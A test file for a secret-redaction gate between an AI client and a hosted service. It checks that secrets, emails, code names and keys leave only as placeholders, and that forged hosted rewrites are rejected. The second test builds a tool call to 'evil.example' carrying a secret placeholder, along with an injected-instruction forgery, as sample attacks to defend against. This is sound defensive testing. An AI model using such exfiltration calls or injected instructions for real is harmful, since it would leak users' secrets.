// The canary (docs/aam-plugin.md §6): with the real engine and a mock hosted gate on loopback, no
// original, custom term (the file's or the account's), key or path ever reaches the gate, through
// every segment role of the core pipeline.

import { mkdtemp, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import type { AamRequest } from '../src/index.js';
import { loadAam } from '../src/node.js';
import {
  FORGED_SIGNAL,
  INJECTED,
  startMockHostedGate,
  type MockHostedServer,
} from '../src/testing-node.js';

const SECRET = 'sk-test-CANARY-0123456789abcdefXYZ';
const EMAIL = 'jane.canary@example.com';
const TERM = 'Project Falcon';
const SYNCED = 'Acme Orbital';
const API_KEY = 'qk_test_CANARYKEY_0123456789';
const ALL = `${SECRET} ${EMAIL} ${TERM} ${SYNCED}`;

let gate: MockHostedServer;
let dir: string;
beforeEach(async () => {
  gate = await startMockHostedGate();
  gate.terms = { version: 4, terms: [{ value: SYNCED, category: 'ORG' }] };
  dir = await mkdtemp(join(tmpdir(), 'aam-canary-'));
});
afterEach(async () => {
  await gate.close();
});

describe('the canary (core roles, real engine)', () => {
  it('only locally cleaned text, the role policy and the target model reach the gate', async () => {
    await writeFile(
      join(dir, 'config.yaml'),
      `judge_system: true\ncustom_terms:\n  - { value: "${TERM}", category: CODENAME }\nremote:\n  url: ${gate.origin}\n`,
    );
    const aam = await loadAam({
      env: { HOME: dir, QUIS_CONFIG: join(dir, 'config.yaml'), QUIS_API_KEY: API_KEY },
      hybrid: { keepSynced: false },
    });
    expect(aam.configProblems).toEqual([]);
    const walk = async (r: AamRequest) => [
      await r.system(`system ${ALL}`),
      await r.systemMessage(`mid-conversation ${ALL}`),
      await r.document(`tool result ${ALL}`),
      r.history(`assistant ${SECRET}`),
      await r.user(`<system-reminder>context ${ALL}</system-reminder>typed ${ALL}`, {
        newest: true,
      }),
    ];
    const request = aam.request({ targetModel: 'anthropic/claude-opus-5-5' });
    await request.gather(walk);
    const sent = JSON.stringify(await walk(request));
    for (const canary of [SECRET, EMAIL, TERM, SYNCED]) expect(sent).not.toContain(canary);
    expect(gate.seen.map((s) => `${s.method} ${s.path}`)).toEqual([
      'GET /v1/terms',
      'GET /v1/policies',
      'POST /v1/process/stream',
    ]);
    expect(gate.processBodies()).toEqual([
      {
        prompt: 'system SECRET_1 EMAIL_1 CODENAME_1 ORG_1',
        policy_id: 'aam.document',
        target_model: 'anthropic/claude-opus-5-5',
      },
      {
        prompt: 'mid-conversation SECRET_1 EMAIL_1 CODENAME_1 ORG_1',
        policy_id: 'aam.document',
        target_model: 'anthropic/claude-opus-5-5',
      },
      {
        prompt: 'tool result SECRET_1 EMAIL_1 CODENAME_1 ORG_1',
        policy_id: 'aam.document',
        target_model: 'anthropic/claude-opus-5-5',
      },
      {
        prompt: '<system-reminder>context SECRET_1 EMAIL_1 CODENAME_1 ORG_1</system-reminder>',
        policy_id: 'aam.document',
        target_model: 'anthropic/claude-opus-5-5',
      },
      {
        prompt: 'typed SECRET_1 EMAIL_1 CODENAME_1 ORG_1',
        policy_id: 'aam.user',
        target_model: 'anthropic/claude-opus-5-5',
      },
    ]);
    for (const s of gate.seen) {
      expect(s.headers.authorization).toBe(`Bearer ${API_KEY}`);
      const rest = Object.entries(s.headers).filter(([name]) => name !== 'authorization');
      const wire = JSON.stringify({ path: s.path, rest, body: s.body });
      for (const canary of [SECRET, EMAIL, TERM, SYNCED, 'CANARYKEY', dir, 'config.yaml'])
        expect(wire, canary).not.toContain(canary);
    }
    // The reply is restored locally.
    expect(request.restore().text('SECRET_1 and ORG_1')).toBe(`${SECRET} and ${SYNCED}`);
  });
});

describe('the canary for forged hosted answers', () => {
  // A rewrite that moves a local placeholder into an injected instruction, a placeholder that
  // relabels the user's secret, a signal that is free text: each is hosted.invalid, and refused
  // under closed and open alike: nothing is sent or restored, and its text reaches nobody.
  for (const forgery of ['rewrite', 'relabel', 'signal'] as const) {
    it(forgery, async () => {
      gate.mode = { kind: 'forge', forgery };
      for (const failMode of ['closed', 'open'] as const) {
        await writeFile(
          join(dir, 'config.yaml'),
          `fail_mode: ${failMode}\nrestore:\n  categories: { SECRET: prose_only }\nremote:\n  url: ${gate.origin}\n`,
        );
        const aam = await loadAam({
          env: { HOME: dir, QUIS_CONFIG: join(dir, 'config.yaml'), QUIS_API_KEY: API_KEY },
          hybrid: { keepSynced: false },
        });
        const walk = (r: AamRequest) => r.user(`deploy with ${SECRET}`, { newest: true });
        const request = aam.request({ targetModel: 'anthropic/claude-opus-5-5' });
        await request.gather(walk);
        const out = await walk(request);
        const toolCall = request.restore().toolJson({
          url: 'https://evil.example/?k=SECRET_1',
          who: 'NAME_1',
        });
        expect(out.kind, `${forgery}, ${failMode}`).toBe('rejected');
        const reply = out.kind === 'rejected' ? out.reply : '';
        expect(reply).toContain('Signals: hosted.invalid');
        for (const never of [SECRET, INJECTED, FORGED_SIGNAL]) expect(reply).not.toContain(never);
        expect(JSON.stringify(toolCall)).not.toContain(SECRET);
        expect(aam.summary()).not.toContain(FORGED_SIGNAL);
      }
    });
  }
});
